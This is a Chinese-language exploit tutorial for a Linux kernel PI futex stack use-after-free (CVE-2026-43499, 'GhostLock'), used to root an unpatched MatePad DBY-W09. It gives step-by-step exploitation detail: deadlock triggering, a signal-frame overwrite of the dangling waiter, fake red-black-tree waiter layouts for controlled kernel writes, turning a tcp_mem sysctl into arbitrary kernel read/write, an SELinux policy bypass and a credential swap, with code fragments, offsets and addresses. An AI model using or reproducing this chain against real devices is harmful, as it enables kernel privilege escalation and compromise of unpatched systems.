# GhostLock-DBY 教程

> 作者：natsuu233 / DeepSeek
> 版本：2.0

⚠⚠⚠观前提示⚠⚠⚠

1. 不要乱下载所谓“适配你的机型”的代码，它们很可能利用漏洞 **偷你的信息和钱、格机**。建议让AI/自己全文检查，并保证设备上没有敏感信息再运行。
2. 临时root也可能**变砖**：有些修改可能留在磁盘，重则不可逆。我之前遇到过黑匣子被deepseek改标签玩坏，重启无法恢复的问题。这在DBY是唯一的崩溃日志记录器。
3. 分发利用代码可能涉及**法律风险**：不要在社区到处张扬，不要对厂商贴脸开大，自己用就好了。

# 本文结构

| 内容 | 章节 | 给谁看 |
| --- | --- | --- |
| 整体原理 | 0～2 章，第 3 章开头的六步图 | 任何人，包括准备移植到别的机型的 |
| DBY 的具体做法 | 第 3 章 | DBY 用户，其他机型可参考 |
| 上机与排错 | 第 4 章 | 任何人，实操前的建议 |

* 本文和《GhostLock-BRE 教程》是姊妹篇，感兴趣可以去读BRE的细节（链接见附录）。

* 2.0 相对 1.0 的变化：
  1. 新增 3.6 节（Prim2 放大器，解决su进程退出4次后，机器卡死重启问题）；
  2. 解释BRE文档里“改 `/proc/sys/vm/*` 的 data 字段能回读”在DBY的错误，并提供解决方案（见 3.6.3）；
  3. 删掉 6.12/x86 那套 auxv 长篇推导——它对 DBY 没有实践价值，参考资料的官方文章里有。

# 0. 基本信息

| 项目 | 内容 |
| --- | --- |
| 漏洞名称 | CVE-2026-43499 代号GhostLock |
| 漏洞类型 | UAF提权到root |
| 影响版本 | 大多数现代Linux内核 |
| 修复版本 | 2026上半年（本机已停更安全补丁，所以未修复） |
| 利用前置条件 | 内核开启 PI futex（大多数安卓设备已开） |
| 复现难度 | 高 |
| 实测设备 | MatePad 11 2021（DBY-W09），鸿蒙 4.2.0.213（C00E100R1P5），内核 4.19.157 |

## 0.1 简单描述提权

1. 用 `syscall` 触发 `PI futex` 死锁，内核回滚这次加锁，回滚代码有 bug，在内核栈上留下一个悬垂指针；
2. 伪造这个指针指向的数据，内核摘红黑树节点的动作就变成了一次受控的 8 字节读写；
3. 用两个 sysctl 把它放大成任意读写；加载一份自定义 SELinux 策略，换掉 cred，`execve` 一个 shell。

## 0.2 实验目的

获取本机（DBY-W09）的**临时 Root**，返回一个交互式 root shell。

## 0.3 DBY 与 BRE 的差异

| 维度 | DBY-W09（本文） | BRE-AL80（姊妹篇） |
| --- | --- | --- |
| 内核 | 4.19.157 | 5.10.43 |
| SoC | 骁龙 865 | 麒麟8000A |
| 基于硬件的保护 | 约等于没有 | HKIP/HHEE（hypervisor 级检查） |
| 临时关 SELinux 的开关 | `selinux_state.initialized`（bool） | `CONFIG_HKIP_SELINUX_PROT=y`，只有 `state->prot` |
| 能不能加载自定义 policy | **能**（临时关掉再加载，加载完全放行） | **不能**（策略在 prmem 只读区），但能换 `permissive_map` 副本，效果差不多 |
| 提权手段 | `cred`/`real_cred` 直接换 `init_cred` | **不能换**（HKIP主动重启），原语改 `cap_effective` + 系统调用`setuid` |
| Prim2 的载体 | `/proc/sys/net/ipv4/tcp_mem` + `udp_mem` | `/proc/sys/vm/user_reserve_kbytes` + `admin_reserve_kbytes` |

所以，**DBY 是“简单版”**——没有 hypervisor 级保护，SELinux 能加载全Permissive策略文件，cred能换成init_cred，无需绕弯子。

## 0.4 代码地图

大概看一眼，稍后分模块讲解。

| 文件 | 作用 |
| --- | --- |
| `main.cpp` | 按环境变量选分支：读 / 写 / `ROOTSHELL` / 自校验；注册信号 handler |
| `init_addrs.cpp` | 载入真机地址等 |
| `const.h` | 常量 |
| `leak_slide.cpp` | perf 泄露 KASLR |
| `signal/` | 信号 handler |
| `prim/` | `Prim`：红黑树受限读写原语 |
| `prim2/` | `Prim2`：零寄生读写原语 |
| `selinux/` | 提权链 |
| `tools.cpp` | 杂项 |

## 0.5 名词约定

- **Prim**：漏洞给的红黑树原语。
- **Prim2**：用 Prim 把两个 sysctl 表项改造成“放大器”，本文也叫零寄生读写原语。
- **槽**：bss区一块全 0 的空间平分为多个槽，一次Prim写原语用掉一个。用完要重启。
- **消费**：对悬垂 waiter 所在线程发一次 `sched_setattr()`，逼内核去解引用那个悬垂指针。
- **寄生写**：写原语副作用带出来的第二笔写。

# 1. 靶场：QEMU 里的 DBY 内核

## 1.1 拓扑

```
+-------------------------------+      +-----------------------+      +----------------------+
|  Windows：VMware Workstation  | ---> |  Ubuntu：qemu         | ---> |  靶场：DBY 的 4.19 内核 |
|                               |      |  qemu-system-aarch64  |      |  跑 exploit           |
+-------------------------------+      +-----------------------+      +----------------------+
```

**注意**：官方文章用的是 `Linux 6.12 + x86_64`，我最初也搭了那套（`参考资料/官方博客原文-x86.txt`）。但 DBY 是 arm64 + 4.19，auxv 方案在 DBY 上根本没有（`CONFIG_CHECKPOINT_RESTORE` 没开），栈布局也完全不同。

搭建细节AI另写了一份：`参考资料/自编译DBY内核并启动.md`，下面讲几个重点。

## 1.2 软件与版本清单

| 角色 | 系统 / 软件 | 版本 | 备注 |
| --- | --- | --- | --- |
| 靶机 | QEMU 里的 Linux 裸内核 | 4.19.157 | DBY 源码自编 |
| 宿主机 | Ubuntu | 24.04 LTS | 建议 2-6 核、2-4G 内存，无 GUI |
| 电脑 | Windows | 11 | 至少 16G 内存 |
| 安卓平板 | MatePad 11 2021（DBY-W09） | 鸿蒙 4.2.0.213 | 补丁版本 C00E100R1P5 |

| 名称 | 版本 / 说明 |
| --- | --- |
| 真机源码 | 华为开源中心（链接见参考资料），内核 4.19.157（只有鸿蒙 4.0.0 的包，但内核版本一致） |
| 交叉编译器 | `clang-r377782d`（clang 10.0.6） |
| QEMU | `qemu-system-aarch64`，`-M virt,secure=on,virtualization=on` |

## 1.3 搭建要点

### 1.3.1 config

以**真机 `config.gz` 为基础**（`adb shell zcat /proc/config.gz`），再补靶场需要的东西。尽量接近真机，不然栈布局、结构体布局变化大、增加靶场到真机的额外工作量。

```sh
scripts/config --file ../out/.config --enable CONFIG_BLK_DEV_INITRD
scripts/config --file ../out/.config --enable CONFIG_RD_GZIP
scripts/config --file ../out/.config --enable CONFIG_DEVTMPFS
scripts/config --file ../out/.config --enable CONFIG_DEVTMPFS_MOUNT
scripts/config --file ../out/.config --enable CONFIG_SERIAL_AMBA_PL011
scripts/config --file ../out/.config --enable CONFIG_SERIAL_AMBA_PL011_CONSOLE

scripts/config --file ../out/.config --enable CONFIG_FUTEX
scripts/config --file ../out/.config --enable CONFIG_FUTEX_PI

scripts/config --file ../out/.config --enable CONFIG_DEBUG_INFO
scripts/config --file ../out/.config --enable CONFIG_KALLSYMS
scripts/config --file ../out/.config --enable CONFIG_KALLSYMS_ALL

scripts/config --file ../out/.config --enable CONFIG_NET_9P
scripts/config --file ../out/.config --enable CONFIG_9P_FS
scripts/config --file ../out/.config --enable CONFIG_NET_9P_VIRTIO
scripts/config --file ../out/.config --enable CONFIG_VIRTIO_PCI
scripts/config --file ../out/.config --enable CONFIG_VIRTIO_MMIO
```

⚠ **不要开 KASAN**：真机不可能开，开了栈布局和时序全变。

### 1.3.2 编译与 initramfs

```sh
# AI写的
make ARCH=arm64 O=../out CC=clang LD=ld.lld ... Image -j$(nproc)
# 产物
out/arch/arm64/boot/Image   # 给 qemu
out/vmlinux                 # 看结构体布局、函数和链接期地址
```

initramfs 是 gzip 压缩的 cpio newc 归档，放静态 BusyBox，`init` 里挂 `/proc /sys /dev /tmp` 和 9p 共享目录，最后 `exec /bin/busybox init`。`etc/inittab` 加一行 `::respawn:-/bin/sh`，否则 `exit` 之后会 panic。

```sh
cd initramfs && find . -print0 | cpio --null -ov --format=newc | gzip -9 > ../out/initramfs.cpio.gz
```

### 1.3.3 慢速盘与 run.sh

信号帧方案（3.3节）需要一个“读起来很慢”的文件，把消费窗口从几十微秒拉到毫秒级。QEMU 侧用 `dm-delay` 模拟：

```sh
dd if=/dev/zero of=slow_disk.img bs=1M count=256
sudo losetup -f slow_disk.img                     # 实际可能是 loop1，以 losetup -a 为准
sudo dmsetup create slow_dev --table "0 262144 delay /dev/loop0 0 50"
sudo mkfs.ext4 /dev/mapper/slow_dev
sudo mount /dev/mapper/slow_dev delay_share/
```

宿主侧还要常驻一个 `fadv`（`参考资料/fadv.cpp`），不停对 `delay_share/erblk` 做 `POSIX_FADV_DONTNEED`，否则 9p 宿主侧的页缓存会让 guest 的缺页直接命中内存，阻塞不生效。

我的 `run.sh`：

```sh
qemu-system-aarch64 \
  -M virt,secure=on,virtualization=on \
  -cpu cortex-a57 \
  -smp 3 \
  -m 512M \
  -kernel out-qemu/Image \
  -initrd out-qemu/initramfs.cpio.gz \
  -append "oops=panic loglevel=0 console=ttyAMA0,115200 earlycon rdinit=/init panic=-1 initcall_blacklist=proc_app_info_init,msm_restart_init" \
  -nographic \
  -no-reboot \
  -virtfs local,path="share",mount_tag=host0,security_model=none \
  -virtfs local,path="delay_share",mount_tag=host1,security_model=none
```

注意：

1. `initcall_blacklist=proc_app_info_init,msm_restart_init`：厂商的 usb_update / msm_restart 线程在 QEMU 的 dummy DTB 下会每 2 秒刷日志，屏蔽掉；
2. `oops=panic` 让 oops 直接 panic，`panic=-1` 不自动重启——靶场崩溃了要能留在现场看。

# 2. 漏洞原理

> 这一章是压缩版。完整推导（含 `rt_mutex_adjust_prio_chain` 的调用链细节）见 BRE 文档 §2，你也可以看参考资料的官方文档。

## 2.1 详情

PI futex 是特殊的 futex。持有 PI futex 的线程 W 想换成另一把 PI futex，可以先在一个普通 futex 上等待，再由线程 main 把它**代理**到目标锁上。

但如果 W 等的时候构成死锁，内核要回滚这次代理：

```c
// kernel/locking/rtmutex.c
int rt_mutex_start_proxy_lock(struct rt_mutex *lock, struct rt_mutex_waiter *waiter,
                              struct task_struct *task)
{
    ...
    ret = __rt_mutex_start_proxy_lock(lock, waiter, task);
    if (unlikely(ret))
        remove_waiter(lock, waiter);   // ret == -EDEADLK 时回滚
    ...
}
```

`remove_waiter()` 里有两行关键代码：

```c
static void remove_waiter(struct rt_mutex *lock, struct rt_mutex_waiter *waiter)
{
    raw_spin_lock(&current->pi_lock);   // current = 内核宏，当前 task_struct
    ...
    current->pi_blocked_on = NULL;      // 错在这里
    raw_spin_unlock(&current->pi_lock);
}
```

`remove_waiter()` 原本只用于一种场景：**当前 task 自己清理自己的 `pi_blocked_on`**。但这里发起代理的是 main，所以 `current` 是 main，被清的是 main 的字段；真正该清的是下面的：

```c
waiter->task->pi_blocked_on = NULL;     // W 的，没清
```

于是 W 的 `pi_blocked_on` 仍然指向 W 内核栈上的 `waiter`，而 W 从 futex 系统调用返回用户态后，那个栈帧被弹出：

```text
W->pi_blocked_on  →  已失效的内核栈地址   （stack-UAF）
```

攻击者只要对 W 发一次 `sched_setattr()`，内核就会去解引用这个悬垂指针，我们称这个动作叫**消费**。

## 2.2 两种内核的 waiter

`rt_mutex_waiter` 在两边都是 88 字节，但字段名不同（5.10 把 `tree_entry` 拆成了 `tree`/`pi_tree`），但不影响利用。

```c
// 4.19（DBY）
struct rt_mutex_waiter {
        struct rb_node        tree_entry;     /*  0  24 */
        struct rb_node        pi_tree_entry;  /* 24  24 */
        struct task_struct   *task;           /* 48   8 */
        struct rt_mutex      *lock;           /* 56   8 */
        unsigned int          major_prio;     /* 64   4 */
        int                   major_only;     /* 68   4 */
        int                   prio;           /* 72   4 */
        u64                   deadline;       /* 80   8 */
};                                            /* 88, 11 个 qword */
```

此外，`struct rt_mutex` 在 DBY 上是 **0x20**（`wait_lock` 4 字节 + 4 填充 + `waiters` 16 + `owner` 8），BRE 上因为开了 `CONFIG_DEBUG_SPINLOCK` 变成 0x30。这个数直接决定一次开机能用几发原语（见 3.4.6）。

## 2.3 总结

```text
制造死锁
   ↓
内核回滚这次加锁
   ↓
remove_waiter() 清错了 task 的 pi_blocked_on
   ↓
W->pi_blocked_on 悬垂
   ↓
用信号帧把这块内核栈改成伪造的 waiter
   ↓
消费：内核拿伪造 waiter 去摘红黑树节点 ⇒ 受控写
```

# 3. 复现步骤

整条链拆成六步：

```text
① 制造 PI futex 死锁，拿到 -EDEADLK 回滚        → 悬垂 waiter
② 用信号帧把悬垂 waiter 改成伪造内容            → 可控的 rt_mutex_waiter
③ 用文件缺页把消费窗口拉长                      → 消费线程来得及动手
④ 消费伪 waiter，把红黑树操作变成 8 字节读写     → Prim
⑤ 用两个 sysctl 把 8 字节写放大成无限次任意读写  → Prim2（不耗槽）
⑥ 换 cred / 过 SELinux，execve                   → root shell
```

## 3.1 稳定触发回滚

要走到 `remove_waiter()`，得让内核真的判出死锁。用三个 futex、三个线程：

- `f_chain`：PI futex，W 先持有；
- `f_target`：PI futex，O 先持有；
- `f_wait`：普通 futex，W 在这里睡，等着被 main 转到 `f_target`。

时序：

1. W 锁 `f_chain`，然后 `FUTEX_WAIT_REQUEUE_PI(f_wait → f_target)`；
2. O 锁 `f_target`，再去锁 `f_chain`（被 W 持有）⇒ O 阻塞；
3. main 发 `FUTEX_CMP_REQUEUE_PI(f_wait → f_target)`，尝试把 W 转过去。

依赖链成了环：

```text
W 等 f_target ──────────► f_target 的 owner 是 O
      ▲                              │
      │                              ▼
f_chain 的 owner 是 W ◄──── O 等 f_chain
```

内核判出死锁 ⇒ 回滚 ⇒ `remove_waiter()` ⇒ W 的 `pi_blocked_on` 悬垂。

同步策略很粗暴，但没有翻车过（`prim.cpp` 的 `Prim::Prim()`）：

```cpp
while (!w_owns_chain || !o_owns_target) asm volatile("yield"); // 两线程都拿到第一把锁
mysleep(100);                                                  // 等 O 真阻塞到 f_chain 上
long r = cmp_requeue_pi(&f_wait, &f_target, 0);
if (r < 0 && errno == EDEADLK) print("-EDEADLK 触发成功");
else exit(1);                                                  // 没拿到就当场退出，别往下跑
```

移植到慢机器上如果偶尔拿不到 `-EDEADLK`，可以把 `mysleep(100)` 换成轮询 O 的 `/proc/<tid>/stat` 状态。

## 3.2 用信号帧覆盖悬垂 waiter

### 3.2.1 为什么是信号帧

官方 x86 文章用 `prctl_set_mm_map` 里的 `user_auxv` 数组。那个接口要 `CONFIG_CHECKPOINT_RESTORE`：

```sh
adb shell 'zcat /proc/config.gz | grep -i CHECKPOINT_RESTORE'
# CONFIG_CHECKPOINT_RESTORE is not set
```

DBY 没开，函数根本不存在。所以我们自己发明一个方案：**信号处理函数返回时，内核会走 `rt_sigreturn`，把用户栈上 sigframe 里的 FP/SIMD 上下文恢复到内核栈**，中间有个 512 字节的局部变量vregs：

```c
// arch/arm64/kernel/signal.c
static int restore_fpsimd_context(struct fpsimd_context __user *ctx)
{
    struct user_fpsimd_state fpsimd;    // 512B，vregs 就在这里
    ...
    err = __copy_from_user(fpsimd.vregs, ctx->vregs, sizeof(fpsimd.vregs));
    ...
}
```

已知：

1. `fpsimd` 是 `rt_sigreturn` 路径上的**内核栈局部变量**；
2. W 之前在同一条内核栈上做过 futex 系统调用，waiter 也是栈上局部变量；

所以：

1. 两次的栈深度接近，所以 `fpsimd.vregs` 和悬垂 waiter 大概率重叠。
2. 改用户栈上 sigframe 里的 vregs，就能伪造内核栈上的悬垂 waiter。

用户侧的布局（`arch/arm64/include/uapi/asm/sigcontext.h`）：

```c
struct fpsimd_context {
    struct _aarch64_ctx head;   // magic = 0x46508001, size
    __u32 fpsr;
    __u32 fpcr;
    __uint128_t vregs[32];      // 32 × 16 = 512 字节
};
```

handler 里暴力扫魔数找它（`find_vregs()`），偏移 `VREGS_OFF = 16`（跳过 head + fpsr + fpcr）。

### 3.2.2 WAITER_IDX：伪 waiter 放在 512B 的第几个 qword

512 字节是 64 个 qword，waiter 只占 11 个，不从 0 开始。`WAITER_IDX` 就是它的起点下标：

```cpp
std::fill_n(v, 512 / 8, 0xBAB1D011BAB1D011);   // 其余填魔数，低位可以换成0到64，万一WAITER_IDX错了，方便崩溃日志里直接看实际WAITER在哪里
memcpy(v + WAITER_IDX, WAITER.data(), WAITER.size() * 8);
```

**这个值是内核构建常量**，换编译器、换机型都可能变：

DBY 真机实测是 **26**（`const.h` 里就是它）。你的机型如果对不上，请自己修改。

标定方法：

1. 靶场上 `hb remove_waiter`，`p waiter` 拿地址；再断在 `restore_fpsimd_context` 的 `__arch_copy_from_user if $x2 == 512`，两次地址一减，除以 8 就是下标；
2. 真机无法连 gdb ，但有崩溃日志：上面的注释。
3. 看不到崩溃日志的真机：DBY没有开pstore，黑匣子只有 `history.log` 能 `adb pull` 直接读（拿到 `Comm/CPU/Stack`），完整的 `last_kmsg` 需要root。只能靶场算个大概，崩溃就往前往后扫。

gdb 里看到盖住的样子：

```asm
0xffffff800caa3cc0:  0xbab1d0110000001a  0xbab1d0110000001b
0xffffff800caa3cd0:  0xbab1d0110000001c  0xbab1d0110000001d
...
```

另外，如果你的机型512B盖不住waiter，请参考官方博客中，别的候选syscall。

### 3.2.3 伪 waiter 的布局

`update_waiter_layout()`（`tools.cpp`）一次性算好三种布局，前三个 qword 不同：

| 下标 | 字段 | 值 | 说明 |
| --- | --- | --- | --- |
| 0 | `tree_entry.__rb_parent_color` | 见 3.4 | 父节点+本节点颜色，决定摘节点走哪个分支 |
| 1 | `tree_entry.rb_right` | 见 3.4 | 右孩子 |
| 2 | `tree_entry.rb_left` | 见 3.4 | 左孩子 |
| 3～5 | `pi_tree_entry` | 0 | 不走 PI 树，省事 |
| 6 | `task` | `&init_task` | 末尾 `wake_up_process(waiter->task)`；init_task 的 state=0，直接早退 |
| 7 | `lock` | 槽地址 | 指向一个全 0 的伪 `rt_mutex` |
| 8 | `major_prio`/`major_only` | 0 | 省事 |
| 9 | `prio` | 130 | 合法 RT 优先级，避免走怪分支 |
| 10 | `deadline` | 0 | 省事 |

## 3.3 拉长消费窗口

### 3.3.1 原理

`rt_sigreturn` 的内部顺序：

```text
svc rt_sigreturn
     ├─ restore_sigframe
     │    └─ restore_fpsimd_context：从高页拷 512B 到内核栈   ← 伪 waiter 落地
     └─ restore_altstack：会读 uc_stack
          → 设法让该页不在内存，并映射到文件 → 文件缺页 → W 睡 D 态   ← 消费窗口
```

也就是说：**伪 waiter 铺好之后，内核还要再读一次信号帧**。让这次读缺页，且缺的页对应磁盘文件（真机 UFS 几十微秒，靶场 dm-delay 50ms），W 就会睡一会儿，足够 main 完成消费。这个页我们叫低页。

要做到“低页缺页”，信号栈必须是文件映射，且 4KB 页边界要切在：

```text
+0x00  frame_start（sp）
 ···                                  低页  ← 打掉它
+0xA0  ────────── 4KB 页边界 ──────────
 ···
+0x250 fpsimd / vregs（伪 waiter）     高页  ← 512B 在这里
 ···
frame_end
```

为什么偏偏是 `+0xA0`：`ucontext` 里的 `uc_stack` 从 `frame + 0x90` 开始，占 24 字节（`sp`/`flags`/`size`），**正好跨过** `frame+0xA0`。低页没了，`restore_altstack()` 读 `uc_stack` 就缺页；高页还在，512B 拷贝正常完成。

### 3.3.2 ss_size 校准

信号栈顶 `sp_top = ss_sp + ss_size`，而 `frame = sp_top - 0x10`（0x10是frame_record），`ss_sp` 是 mmap 返回的 4KB 对齐地址，所以

```text
frame & 0xFFF = (ss_size - 0x10) & 0xFFF
```

想要 `frame & 0xFFF == WANT_PGOFF == 0xF60`（因为 `0x1000 - 0xA0 = 0xF60`），只要调 `ss_size`。`setup_altstack()` 的做法：先给 64KB，发一次信号让 handler 记下 `frame` 的低 12 位，差多少就把 `size` 加减多少，最多试 10 次——DBY实际上一次就中。

### 3.3.3 handler 为什么要手写汇编切栈

handler 自己就运行在这个信号栈上，而它要 `MAP_FIXED` 把低页换掉——正在用的页被换掉，当场崩。所以入口先切到一块普通 C 数组栈：

```asm
l11_tramp:
    mov x19, sp              // 存下内核给的信号栈指针
    ldr x9, =handler_stack
    ldr x9, [x9]
    mov sp, x9                // 切到 mystack
    bl  l11_body              // 铺 waiter、打掉低页
    mov sp, x19               // 回信号栈
    mov x8, #139              // __NR_rt_sigreturn
    svc #0
    brk #0                    // 不该走到
```

`l11_body()` 干这几件事：找 vregs → 填魔数 + 伪 waiter → `posix_fadvise(DONTNEED)` 丢页缓存 → `MAP_FIXED` 把低页换成文件映射（文件在 `setup_store()` 里被填 0，所以读进来是全 0）→ 置 `w_done = 1`。

### 3.3.4 DELTA：从 w_done 到消费

`w_done = 1` 之后就进入 `restore_sigframe`，512B 落地需要一点时间。`DELTA` 就是 main 看到 `w_done` 后再等多少**微秒**才发 `sched_setattr()`：

| 环境 | DELTA | 原因 |
| --- | --- | --- |
| 真机（PAD=1） | 20 µs | UFS 缺页比这个还慢一些（约50us） |
| 靶场 | 5000 µs | 慢速盘 50ms，窗口宽得多 |

三个必须遵守的纪律：

1. `getenv("DELTA")` 要在**等 `w_done` 之前**读完 —— 读环境变量本身是系统调用，会把窗口拉长；
2. `l11_body` 置 `w_done` 后**不许再打印**（`write()` 是系统调用，会拉长窗口、改栈）；
3. （AI写的）跑之前让系统静置：`top -b -n 1` 的 CPU 空闲 ≥70%。否则`DELTA` 很容易抖。

**别用无线 adb**。无线 adb 的延迟抖动会让 `DELTA` 完全失效；调试一律 USB。

## 3.4 Prim：红黑树读写原语

### 3.4.1 相关结构

```c
struct rb_node {
        unsigned long  __rb_parent_color;   /* 0  8 */
        struct rb_node *rb_right;           /* 8  8 */
        struct rb_node *rb_left;            /* 16 8 */
} __attribute__((aligned(8)));
```

`__rb_parent_color` 同时存父指针和颜色：低 2 位是自己颜色，其余是父指针。`RB_RED = 0`、`RB_BLACK = 1`。

**尽量删红节点**：黑节点删除会触发 rebalance，代码逻辑不可控。

### 3.4.2 消费路径

```text
（AI写的）
__sched_setscheduler
  └─ rt_mutex_adjust_pi(W)
       └─ 读 W->pi_blocked_on（悬垂，指到我们伪造的 waiter）
            └─ rt_mutex_adjust_prio_chain(lock = waiter->lock, ...)
                 └─ rt_mutex_dequeue(lock, waiter)
                      └─ rb_erase_cached(&waiter->tree_entry, &lock->waiters)
```

`rb_erase` 摘节点时有两笔写：更新“孩子的父亲”（子承父色）和更新“父亲的某个孩子”。用 `tree_entry` 的三个字段可以把其中一笔落到 `VICTIM`，写入 `PAYLOAD`：

```text
*VICTIM = PAYLOAD
```

`VICTIM` 是被写的地址，`PAYLOAD` 是被写的值。**注意 Prim 的入参都是链接期地址**，内部统一 `+kaslr_slide`（`write_link_no_lock()` 第一行就是 `VICTIM = addr + kaslr_slide`）。下面是3种waiter布局：

### 3.4.3 布局 0：写 8 字节，寄生写落 PAYLOAD

```cpp
// *VICTIM = PAYLOAD, *PAYLOAD = (VICTIM - 8) | 1
{ (VICTIM - 8) | 1, PAYLOAD, 0,  0,0,0, INIT_TASK, LOCK, 0,130,0 }
```

内核视角：

```text
      父节点 = VICTIM - 8（假的）
            │
      要摘的节点（伪 waiter）
      /                 \
 左孩子 0          右孩子 PAYLOAD
```

两笔写：

1. `*(u64*)VICTIM = PAYLOAD` —— 我们要的；
2. `*(u64*)PAYLOAD = (VICTIM - 8) | 1` —— **寄生写**。

这两笔写分别来自：

1. 要摘的节点只有右孩子：更新父节点右孩子；
2. 更新右孩子父节点、子承父色：右孩子rb_parent_color = 要摘的节点rb_parent_color。

限制：

- `PAYLOAD` 必须 4 字节对齐（低 2 位是颜色；实测 2 字节也行，颜色只有 1 bit）；
- `[PAYLOAD, PAYLOAD+8)` 可写，`VICTIM` 8 字节可写；
- `VICTIM+8` 要**可读**（`__rb_change_child()` 会读 `parent->rb_left`）。

### 3.4.4 布局 1：寄生写挪到 PAYLOAD+8

```cpp
// *VICTIM = PAYLOAD, *(PAYLOAD + 8) = VICTIM
{ PAYLOAD, 0, VICTIM,  0,0,0, INIT_TASK, LOCK, 0,130,0 }
```

```text
     幻影父节点 PAYLOAD
            │
      要摘的节点（伪 waiter）
      /                 \
左孩子 VICTIM        右孩子 0
```

- 子承父色：`*(u64*)VICTIM = PAYLOAD` —— 第一笔，就是我们要的；
- 更新父亲：父节点是幻影节点，`__rb_change_child()` 里 `parent->rb_left == old` 几乎不可能成立（那是野指针解引用），于是走 `else`：

```c
if (parent) {
    if (parent->rb_left == old) WRITE_ONCE(parent->rb_left, new);
    else                        WRITE_ONCE(parent->rb_right, new);  // 走这里
} else WRITE_ONCE(root->rb_node, new);
```

⇒ `*(u64*)(PAYLOAD + 8) = VICTIM`。

好处很实际：当 `PAYLOAD` 本身是“不能踩”的字段时，可以把寄生写引到它后面 8 字节。**Prim2 的构造全靠这个布局**（3.6.5）。

限制：`[PAYLOAD, PAYLOAD+16)` 可写；`PAYLOAD+0x10` 可读。

### 3.4.5 布局 2：纯 0 写，无寄生

```cpp
// *VICTIM = 0
{ VICTIM - 8, 0, 0,  0,0,0, INIT_TASK, LOCK, 0,130,0 }
```

节点是叶子，只有一笔写 `*(u64*)VICTIM = 0`，没有孩子所以没有子承父色。

⚠ `VICTIM - 8` 的 bit0 必须是 0（红），也就是之前说的2字节对齐。如果 `VICTIM` 是奇数，`(VICTIM-8)` 的 bit0 = 1 被当成黑色，内核会进 `__rb_erase_color()` 拿假父节点爬树，基本必崩。实际用的 `VICTIM` 都是 8 字节对齐的内核地址，所以没事——`check_addr()` 会拦住不对齐的。

这是**修寄生写的专用工具**：先用 0/1 号布局写，再用 2 号把被踩的地方清零（当然，前提是这个位置填0合法）。

### 3.4.6 槽：一次开机 63 发

每个伪 `rt_mutex` 要一块全 0 的 0x20 空间，放在 `.bss` 末尾的链接填充区：

```text
0xffffff800c3b5000   selinux_state（= __bss_stop - 0x1000）
        ...
0xffffff800c3b5800   LINK_LOCK_START = __bss_stop - 0x800
                     slot 0 … slot 63，每个 0x20，共 0x800
0xffffff800c3b6000   __bss_stop    ← 紧随其后是 idmap_pg_dir，绝对不碰
```

- `LINK_SLOT_SIZE = 0x20`（`sizeof(rt_mutex)`，用 `pahole -C rt_mutex vmlinux` 自己量）；
- `LINK_SLOT_MAX = 62`，即 `SLOT=0..62` 共 **63 发**；
- slot 63 被 `Prim` 构造函数拿去当 `maxlen` 那发寄生写的落点（见 3.5），所以不能用。

**同一次开机每消费一次必须换槽**：槽里的“锁状态”会被上一次消费改写。程序每发都打印：

```text
[rb_write] ===== 写原语开始，SLOT=3 VICTIM=... PAYLOAD=... LAYOUT=1
```

槽用完了必须重启。

### 3.4.7 消费必须“真的改点东西”

```cpp
long Prim::sched_setattr_batch(long tid) {
    sched_attr a{}; a.size = sizeof(a);
    a.sched_policy = (SLOT & 1) ? SCHED_OTHER : SCHED_BATCH;   // 必须变
    a.sched_nice = 19;
    return syscall(SYS_sched_setattr, tid, &a, 0);
}
```

`__sched_setscheduler()` 在 `policy == p->policy && nice 没变` 时**直接 return 0**，走不到 `rt_mutex_adjust_pi()`，这一发就白消费了。用 `SLOT` 的奇偶交替 policy，保证每发都是真的。

### 3.4.8 封装

`Prim` 是单例：构造时开 W/O 两个线程、完成一次死锁回滚、再把 `maxlen` 写成负数（3.5节）。之后每次 `read_link()` / `write_link()` 就是“涂栈 → 等 w_done → 延迟 → 消费 → `SLOT++`”。

```cpp
// 注意是链接期地址
void Prim::write_link(unsigned long addr, unsigned long val, int layout);   
void Prim::read_link(unsigned long addr, std::vector<unsigned long> &data, unsigned long n, int layout);
```

`read_link()` 带一层缓存：地址和布局都没变就直接读，省一发槽。布局 2 不能用于读（它是纯 0 写），传 2 直接报错退出。

`derive_now()`（BRE 那边叫 `cleanup_now()`）用于 `exec` 前：置 `dontuse`，通知 W/O 退出循环、`join`，并解锁 `f_chain`/`f_target`。**不做这一步直接 `execve` 会崩**——`de_thread()` 会拆掉阻塞的 PI 线程，内核可能再摸到悬垂 waiter。

## 3.5 可变长有界读：改 `tcp_mem` 的 maxlen

### 3.5.1 读接口

`/proc/sys/net/ipv4/tcp_mem` 的数据来源是一个 `ctl_table`：

```c
struct ctl_table {
        const char *procname;    /*  0  8   "tcp_mem" */
        void       *data;        /*  8  8   → 3 个 unsigned long */
        int         maxlen;      /* 16  4   = 24 */
        umode_t     mode;        /* 20  2 */
        struct ctl_table *child; /* 24  8 */
        proc_handler *proc_handler; /* 32 8 */
        ...
};                                    /* 64 */
```

读这个文件时内核执行：

```c
left  = *lenp;                 // 用户 read() 的 count
vleft = table->maxlen / 8;     // 表项声称能装几个 u64
for (i = table->data; left && vleft--; i++)
    proc_put_long(&buffer, &left, *i);   // 从 data 指向的地方取一个 u64，转十进制
```

所以只要把 `data` 改成目标地址，这个文件就把目标地址开始的内存当十进制打出来——这就是**读原语**。而 `vleft` 只要永远不为 0，就能读任意长。

### 3.5.2 把 maxlen 写成负数

`maxlen` 是 `int`，想办法写成负数（<= -8）后 `maxlen / 8` 也是负数，`left && vleft--` 恒成立。

我的做法（`Prim::Prim()`）：

```cpp
write_link(LINK_TCPMEM_DATA + 4,                                  
           LINK_LOCK_START + (LINK_SLOT_MAX + 1) * LINK_SLOT_SIZE, // = slot 63
           0);
```

`VICTIM = data 字段 + 4`，**故意不对齐**：一个 8 字节写跨过 `data` 的高半部分和 `maxlen`。写进去的值是 `PAYLOAD + slide`，`PAYLOAD` 是 `.bss` 里 slot 63 的地址（`0xffffff800c3b5fe0`），于是：

- 高 4 字节 = `0xffffff80 + (slide >> 32)`，落在 `maxlen` 上 ⇒ 形如 `0xffffff9x`，当 `int` 是负数 ⇒ `maxlen / 8` 也是负数。
- 低 4 字节落在 `data` 的高半部分 ⇒ 这一刻 `tcp.data` 是**野指针**。没关系：紧接着的第一次 `read_link()`（或 Prim2 构造里的自检读）会把 `data` 整个重写成真地址；在那之前别去 `cat tcp_mem`；
- 寄生写 `*(u64*)PAYLOAD = (VICTIM - 8) | 1` 落在 slot 63，刚好在槽区后面。这也解释了为什么 `LINK_SLOT_MAX = 62` 而不是 63。

### 3.5.3 读的代价

读一次不是免费的：把 `data` 改成 `addr` 的那一发要消耗一个槽，而且寄生写会落在读窗口里：

